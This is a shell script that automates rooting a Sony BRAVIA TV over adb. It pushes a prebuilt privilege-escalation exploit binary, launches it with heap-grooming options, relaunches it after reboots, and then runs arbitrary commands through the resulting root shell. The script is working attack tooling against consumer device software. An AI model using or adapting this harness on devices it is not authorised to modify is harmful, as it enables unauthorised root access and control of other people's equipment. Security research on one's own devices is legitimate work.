#!/bin/sh
# tv-root.sh - drive the root shell on the Sony BRAVIA TV (192.168.1.155)
#
#   ./tv-root.sh --start        boot the root shell (ONCE PER TV BOOT, takes ~9 min)
#   ./tv-root.sh "command"      run a command as root and print its output
#   ./tv-root.sh --status       is the root shell alive?
#
# Temp root per boot: after a TV reboot, run --start again.

TV=192.168.1.155:5555
BIN=/data/local/tmp/exploit-bravia-x90k
LOG=/data/local/tmp/run.out
RCMD=/data/local/tmp/rcmd
ARGS="--cred --geo-direct --self-trigger --fresh-socks 800 --late-holes 300 --stripe-drain 200 --stripe-drain2 150"   # SID_AUTO: the exploit leaks its own shell sid

adb_cmd() {
    adb connect $TV >/dev/null 2>&1
    timeout 30 adb -s $TV shell "$@" 2>/dev/null
}

# probe the root server: it must ANSWER, not merely exist as some root sh
server_probe() {
    tok="PONG_$(date +%s)"
    before=$(adb_cmd "grep -ac CMDDONE_MARKER $LOG 2>/dev/null")
    adb_cmd "echo \"echo $tok\" > $RCMD"
    sleep 2
    adb_cmd "tail -6 $LOG" | tr -d '\r' | grep -q "$tok"
}

case "$1" in
--stop)
    # clean close: the root server executes "exit" itself (its loop runs our
    # command file), so the shell terminates normally, every fd is closed by
    # the kernel and the process table entry disappears - no kill, no orphans.
    if server_probe; then
        adb_cmd "echo exit > $RCMD"
        sleep 2
        if server_probe; then
            echo "server did not exit; force-removing files anyway"
        else
            echo "root shell exited cleanly"
        fi
    else
        echo "no live root session"
    fi
    adb_cmd "rm -f $RCMD /data/local/tmp/run.out /data/local/tmp/selfmark /data/local/tmp/exploit.prog /data/local/tmp/root_out /data/local/tmp/.sidleak 2>/dev/null"
    echo "temp files removed (exploit binary kept: --start reuses it, or delete /data/local/tmp/exploit-bravia-x90k to remove everything)"
    ;;
--status)
    if server_probe; then
        echo "ROOT SHELL ALIVE (answered a probe command)"
    else
        echo "root shell NOT answering - use: ./tv-root.sh --start"
    fi
    ;;
--start)
    # push the binary only when it is missing on the TV or differs from the
    # local release/ copy (so a rebuilt exploit actually replaces the old one)
    here="$(cd "$(dirname "$0")/.." && pwd)"
    loc="$here/release/exploit-bravia-x90k"
    [ -f "$loc" ] || { echo "missing $loc"; exit 1; }
    lsum=$(shasum -a 256 "$loc" | awk "{print \$1}")
    rsum=$(adb_cmd "sha256sum $BIN 2>/dev/null" | awk "{print \$1}")
    if [ -z "$rsum" ] || [ "$rsum" != "$lsum" ]; then
        echo "pushing exploit to TV..."
        adb connect $TV >/dev/null 2>&1
        adb -s $TV push "$loc" $BIN >/dev/null 2>&1
        adb_cmd "chmod 755 $BIN"
    fi
    # INSTANCE_GUARD: never launch a second exploit while one is running - two
    # instances poison each other's heap grooming and neither lands.
    running=$(adb_cmd "ps -A | grep -c exploit-bravia")
    if [ -n "$running" ] && [ "$running" -gt 0 ]; then
        echo "an exploit instance is already running - waiting for it instead of launching another"
    else
        adb_cmd "cd /data/local/tmp && rm -f selfmark root_out rcmd exploit.prog .sidleak && \
                 nohup $BIN $ARGS > run.out 2>&1 &" >/dev/null
    fi
    echo "exploit launched; waiting for the root shell (up to ~12 min)..."
    i=0
    while [ $i -lt 40 ]; do
        sleep 15; i=$((i+1))
        adb connect $TV >/dev/null 2>&1
        m=$(timeout 30 adb -s $TV shell "cat /data/local/tmp/selfmark 2>/dev/null" 2>/dev/null | tr -d '\r')
        case "$m" in
            *R*) echo "markers: $m"; echo "ROOT SHELL UP."; exit 0;;
        esac
        up=$(timeout 20 adb -s $TV shell uptime 2>/dev/null | tr -d '\r')
        echo "  [$i] waiting... ($up)"
        # reboot detection: parse the TV uptime into minutes ("up H:MM" or
        # "up N min"); a *decrease* means a real reboot (an "offline" error
        # only means adbd dropped the connection - not a reboot).
        mins=$(echo "$up" | sed -n "s/.*up \([0-9]*\):\([0-9]*\).*/\1 \2/p" | awk "{print \$1*60+\$2}")
        [ -z "$mins" ] && mins=$(echo "$up" | sed -n "s/.*up \([0-9]*\) min.*/\1/p")
        if [ -n "$mins" ] && [ -n "$lastmins" ] && [ "$mins" -lt "$lastmins" ]; then
            echo "TV rebooted (uptime $lastmins -> $mins min) - restarting the exploit"
            adb_cmd "cd /data/local/tmp && rm -f selfmark rcmd exploit.prog && \
                     nohup $BIN $ARGS > run.out 2>&1 &" >/dev/null
        fi
        lastmins=$mins
    done
    echo "TIMED OUT - check: adb -s $TV shell 'cat /data/local/tmp/selfmark; tail /data/local/tmp/exploit.prog'"
    exit 1
    ;;
"")
    echo "usage: $0 --start | --status | \"command\""; exit 1;;
*)
    CMD="$*"
    # is the server alive?
    if ! server_probe; then
        echo "root shell not answering - use: $0 --start"; exit 1
    fi
    adb_cmd "cp /dev/null $RCMD 2>/dev/null; echo '$CMD' > $RCMD"
    sleep 3
    i=0
    while [ $i -lt 10 ]; do
        out=$(adb_cmd "tail -40 $LOG" | tr -d '\r')
        if echo "$out" | grep -q "===END==="; then
            echo "$out" | awk '/===CMD===/{buf="";f=1;next} /===END===/{last=buf;f=0;next} f{buf=buf $0 "\n"} END{printf "%s", last}'
            adb_cmd "cp /dev/null $RCMD" >/dev/null
            exit 0
        fi
        sleep 2; i=$((i+1))
    done
    echo "$out" | tail -10
    ;;
esac
